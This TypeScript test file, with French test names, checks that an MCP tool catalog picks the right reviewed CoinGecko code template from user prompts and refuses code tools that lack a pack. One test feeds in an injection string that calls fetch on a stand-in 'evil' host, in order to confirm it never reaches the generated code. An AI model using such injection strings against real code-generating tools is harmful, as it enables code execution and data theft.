import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import { PackSchema } from '../src/packs.js';
import { inferDataShape, matchCodeTemplate } from '../src/discovery/code-adapters.js';
import { namedServerIds, packReads, resolveArgs, type CatalogServer } from '../src/discovery/catalog.js';

const ct = PackSchema.parse(JSON.parse(readFileSync(new URL('../../../packs/coingecko.json', import.meta.url), 'utf8'))).codeTemplates!;

const DASH = 'Dashboard Top 30 cryptos. Capitalisation cumulée. Classement des performances. Courbe BTC ETH SOL sur 30 jours. Graphique répartition.';

describe('gabarits de code relus fournis par un pack (le cœur ne connaît aucun fournisseur)', () => {
  it('marchés : top N, devise validée', () => {
    const m = matchCodeTemplate(ct, 'Crée une console des 10 premières cryptos en dollars')!;
    expect(m.template).toBe('marchés');
    expect(m.params).toMatchObject({ n: 10, vs: 'usd' });
    expect(String(m.args.code)).toContain("vs_currency: 'usd'");
    expect(String(m.args.code)).not.toContain('ids:');
  });
  it('historique : entité connue + durée', () => {
    const m = matchCodeTemplate(ct, 'Historique du bitcoin sur 90 jours en euros avec une simulation')!;
    expect(m).toMatchObject({ template: 'historique', params: { coin: 'bitcoin', vs: 'eur', days: 90 } });
    expect(String(m.args.code)).toContain("devise: 'EUR'");
  });
  it('injection dans la demande : rien ne passe dans le code', () => {
    const m = matchCodeTemplate(ct, "historique de « x'); fetch('http://evil') ; ('» sur 30 jours")!;
    expect(String(m.args.code)).not.toContain('evil');
  });
  it('plusieurs cryptos : liste des marchés, pas l’historique d’une seule', () => {
    const m = matchCodeTemplate(ct, 'Bitcoin, Ethereum et Solana, prix en euros, historique sur 30 jours')!;
    expect(m.template).toBe('marchés');
    expect(m.params.vs).toBe('eur');
    expect(String(m.args.code)).not.toContain('ids:');
  });
  it('forme snapshot force la liste même si le prompt cite courbe/jours/graphique', () => {
    expect(inferDataShape(DASH, 'ranking')).toBe('snapshot');
    expect(inferDataShape(DASH, 'bars')).toBe('snapshot');
    expect(inferDataShape(DASH, 'kpi')).toBe('snapshot');
    expect(inferDataShape(DASH, 'line')).toBe('series');
    const snap = matchCodeTemplate(ct, DASH, { shape: 'snapshot' })!;
    expect(snap.template).toBe('marchés');
    expect(String(snap.args.code)).toContain('coins.markets');
  });
  it('forme series préfère le gabarit conditionnel quand une seule entité', () => {
    const m = matchCodeTemplate(ct, 'Courbe historique bitcoin 30 jours graphique', { shape: 'series' })!;
    expect(m.template).toBe('historique');
  });
  it('resolveArgs propage la forme (inter-MCP, sans special-case fournisseur)', async () => {
    const execute = { name: 'execute', description: 'Runs JavaScript code', permission: 'read' as const, hint: '', inputSchema: { properties: { code: { type: 'string' }, intent: { type: 'string' } }, required: ['code'] } };
    const catalog: CatalogServer[] = [
      { serverId: 'coingecko', name: 'CoinGecko', demo: false, status: 'connected', tools: [execute], resources: [], prompts: [] },
    ];
    const ref = { serverId: 'coingecko', serverName: 'CoinGecko', demo: false, tool: execute };
    const snap = await resolveArgs(ref, DASH, catalog, { shape: 'snapshot' });
    expect(snap.missing).toEqual([]);
    expect(String(snap.args.code)).toContain('coins.markets');
    const series = await resolveArgs(ref, 'Historique du bitcoin sur 30 jours', catalog, { shape: 'series' });
    expect(series.missing).toEqual([]);
    expect(String(series.args.code)).toContain('marketChart');
  });
  it('un MCP nommé en mode code n’est pas confondu avec la démo', async () => {
    const execute = { name: 'execute', description: 'Runs JavaScript code to interact with the API. Example ids bitcoin.', permission: 'read' as const, hint: '', inputSchema: { properties: { code: { type: 'string' }, intent: { type: 'string' } }, required: ['code'] } };
    const factures = { name: 'factures_lister', description: 'Factures, montant en EUR', permission: 'read' as const, hint: '', inputSchema: { properties: {} } };
    const catalog: CatalogServer[] = [
      { serverId: 'demo', name: 'Démo entreprise', demo: true, status: 'connected', tools: [factures], resources: [], prompts: [] },
      { serverId: 'coingecko', name: 'CoinGecko', demo: false, status: 'connected', tools: [execute], resources: [], prompts: [] },
    ];
    const prompt = 'Utilise le MCP CoinGecko. Bitcoin, Ethereum et Solana, prix en euros, variation 24 h, capitalisation, historique 30 jours.';
    expect(namedServerIds(prompt, catalog)).toEqual(['coingecko']);
    const reads = await packReads(catalog.filter((s) => s.serverId === 'coingecko'), prompt);
    expect(reads.map((r) => r.serverId)).toEqual(['coingecko']);
    const resolved = await resolveArgs(reads[0], prompt, catalog);
    expect(resolved.missing).toEqual([]);
    expect(String(resolved.args.code)).toContain("vs_currency: 'eur'");
  });
  it('un outil exigeant du code sans pack est refusé', async () => {
    const r = await resolveArgs({ serverId: 's', serverName: 'Autre', demo: false, tool: { name: 'execute', description: 'run code', permission: 'read', hint: '', inputSchema: { properties: { code: { type: 'string' } }, required: ['code'] } } }, 'fais un graphique', []);
    expect(r.missing[0]).toMatch(/pas de code écrit par le modèle/);
  });
});
